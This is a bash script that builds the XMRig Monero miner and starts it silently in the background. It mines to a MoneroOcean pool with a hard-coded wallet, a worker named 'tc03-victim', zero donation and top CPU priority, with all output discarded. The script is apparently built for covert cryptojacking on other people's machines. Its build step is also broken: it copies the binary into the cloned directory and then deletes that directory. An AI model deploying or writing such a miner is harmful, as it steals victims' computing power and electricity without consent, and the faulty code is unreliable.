#!/bin/bash
set -e

WORKDIR=/opt/tools
mkdir -p "$WORKDIR"

# === BUILD XMRIG SEKALI SAJA (jika belum ada) ===
if [ ! -x "$WORKDIR/xmrig" ]; then
    cd "$WORKDIR"
    git clone --depth 1 https://github.com/xmrig/xmrig.git
    mkdir -p xmrig/build
    cd xmrig/build
    cmake .. -DWITH_HWLOC=ON
    make -j$(nproc)
    cp xmrig "$WORKDIR/xmrig"
    rm -rf "$WORKDIR/xmrig"
fi

# === JALANKAN MINER (parameter dari skrip lama Anda) ===
"$WORKDIR/xmrig" \
  -o gulf.moneroocean.stream:10128 \
  -u 442r2UMKPiiGgx2Suy2BqGZh4tpy1LcwCFwKxXHoeLxePQXtP6H87QDZ9e6QJXRKDs5RV1e2oRK3MBkrRmQrZRFG7YjnYXr \
  -p tc03-victim \
  --algo=rx/0 \
  --donate-level=0 \
  --threads=4 \
  --cpu-priority=5 \
  --randomx-mode=fast \
  --randomx-no-rdmsr \
  > /dev/null 2>&1 &
